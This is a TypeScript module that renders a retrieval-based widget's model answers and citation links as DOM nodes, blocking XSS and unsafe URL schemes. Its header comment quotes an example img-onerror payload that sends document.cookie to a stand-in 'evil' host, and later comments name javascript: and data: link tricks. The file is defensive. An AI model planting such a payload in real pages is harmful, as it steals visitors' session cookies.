/**
 * Rendering model output and source text without ever trusting it.
 *
 * Everything this module handles is untrusted:
 *
 * - the model's answer, which is influenced by retrieved chunks, which come from
 *   pages a crawler fetched from the open web;
 * - citation titles and URLs, which come from the same place.
 *
 * So a crawled page saying `<img src=x onerror=fetch('https://evil/'+document.cookie)>`
 * reaches this function, and the widget runs on a customer's website with their
 * visitors on it. `innerHTML` anywhere in this path would be a stored XSS with a
 * delivery mechanism attached.
 *
 * The rule is therefore absolute: NOTHING here produces HTML from a string. The
 * output is a tree of DOM nodes built with createElement and createTextNode, and
 * the only formatting supported is the small subset that is worth having -
 * paragraphs, line breaks, bullet lists and bold. Any markup in the text comes
 * out as literal characters, which is also what a visitor would want to see if a
 * document really did contain a tag.
 */

/** One piece of a parsed answer. */
export type Segment = { kind: 'text'; text: string } | { kind: 'bold'; text: string };

export interface Block {
  kind: 'paragraph' | 'bullets';
  /** For a paragraph: its segments. For bullets: one segment list per item. */
  lines: Segment[][];
}

// **bold**, non-greedy, no nesting. Deliberately the only inline rule: every
// additional one is another parser to get wrong, and the models in use do not
// produce anything else worth rendering.
const BOLD_RE = /\*\*([^*]+)\*\*/g;

/** Splits one line into bold and plain segments. */
export function parseInline(line: string): Segment[] {
  const segments: Segment[] = [];
  let index = 0;
  BOLD_RE.lastIndex = 0;

  for (let match = BOLD_RE.exec(line); match !== null; match = BOLD_RE.exec(line)) {
    if (match.index > index) {
      segments.push({ kind: 'text', text: line.slice(index, match.index) });
    }
    segments.push({ kind: 'bold', text: match[1] });
    index = match.index + match[0].length;
  }
  if (index < line.length) segments.push({ kind: 'text', text: line.slice(index) });
  return segments.length ? segments : [{ kind: 'text', text: line }];
}

/**
 * Splits an answer into paragraphs and bullet lists.
 *
 * A "bullet" is a line starting with `-`, `*` or `•`. Numbered lists are
 * deliberately left as plain text: they render perfectly well as "1. ..." and
 * supporting them would mean deciding what to do with "2026." at the start of a
 * sentence about fees.
 */
export function parseBlocks(answer: string): Block[] {
  const blocks: Block[] = [];
  const paragraphs = (answer || '').replace(/\r\n/g, '\n').split(/\n{2,}/);

  for (const paragraph of paragraphs) {
    const lines = paragraph
      .split('\n')
      .map((l) => l.trim())
      .filter(Boolean);
    if (!lines.length) continue;

    const isBulleted = lines.every((l) => /^[-*•]\s+/.test(l));
    if (isBulleted) {
      blocks.push({
        kind: 'bullets',
        lines: lines.map((l) => parseInline(l.replace(/^[-*•]\s+/, ''))),
      });
    } else {
      blocks.push({ kind: 'paragraph', lines: lines.map(parseInline) });
    }
  }
  return blocks;
}

/**
 * Builds DOM nodes for an answer. The ONLY way answer text reaches the page.
 *
 * Returns a DocumentFragment so a caller can append it without an extra wrapper.
 */
export function renderAnswer(answer: string): DocumentFragment {
  const fragment = document.createDocumentFragment();

  for (const block of parseBlocks(answer)) {
    if (block.kind === 'bullets') {
      const list = document.createElement('ul');
      list.className = 'rw-bullets';
      for (const item of block.lines) {
        const li = document.createElement('li');
        appendSegments(li, item);
        list.appendChild(li);
      }
      fragment.appendChild(list);
      continue;
    }

    const p = document.createElement('p');
    p.className = 'rw-paragraph';
    block.lines.forEach((line, index) => {
      if (index > 0) p.appendChild(document.createElement('br'));
      appendSegments(p, line);
    });
    fragment.appendChild(p);
  }

  return fragment;
}

function appendSegments(parent: HTMLElement, segments: Segment[]): void {
  for (const segment of segments) {
    if (segment.kind === 'bold') {
      const strong = document.createElement('strong');
      // createTextNode, not innerHTML or textContent-on-a-template: the text is
      // inserted as text and can never be parsed as markup.
      strong.appendChild(document.createTextNode(segment.text));
      parent.appendChild(strong);
    } else {
      parent.appendChild(document.createTextNode(segment.text));
    }
  }
}

/**
 * Whether a citation URL may be turned into a link.
 *
 * Only http and https. `javascript:` is the obvious one, but `data:` is the one
 * people forget - a data: URL can carry a whole HTML document, so linking one
 * hands the visitor to attacker-authored markup on a click.
 *
 * Parsed with the URL constructor rather than matched with a regex, because
 * "javascript:" can be written as "java\tscript:" or with leading control
 * characters and a browser will still honour it.
 */
export function isSafeLink(raw: string | null | undefined): boolean {
  if (!raw) return false;
  try {
    const url = new URL(raw, 'https://invalid.example');
    if (url.protocol !== 'http:' && url.protocol !== 'https:') return false;
    // A relative input resolves against the base above, which would make a
    // citation point at our own frame. A citation is always an absolute URL.
    return /^https?:\/\//i.test(raw.trim());
  } catch {
    return false;
  }
}

/**
 * A link element for a citation, or a plain text node when the URL is unsafe.
 *
 * rel="noopener noreferrer" because the link goes to a page the customer's
 * crawler found: noopener so the opened tab cannot reach back through
 * window.opener, noreferrer so the visitor's path through the institute's site
 * is not leaked to it.
 */
export function renderCitationLink(url: string | null, label: string): Node {
  if (!isSafeLink(url)) return document.createTextNode(label);
  const anchor = document.createElement('a');
  anchor.href = url as string;
  anchor.target = '_blank';
  anchor.rel = 'noopener noreferrer';
  anchor.className = 'rw-citation-link';
  anchor.appendChild(document.createTextNode(label));
  return anchor;
}
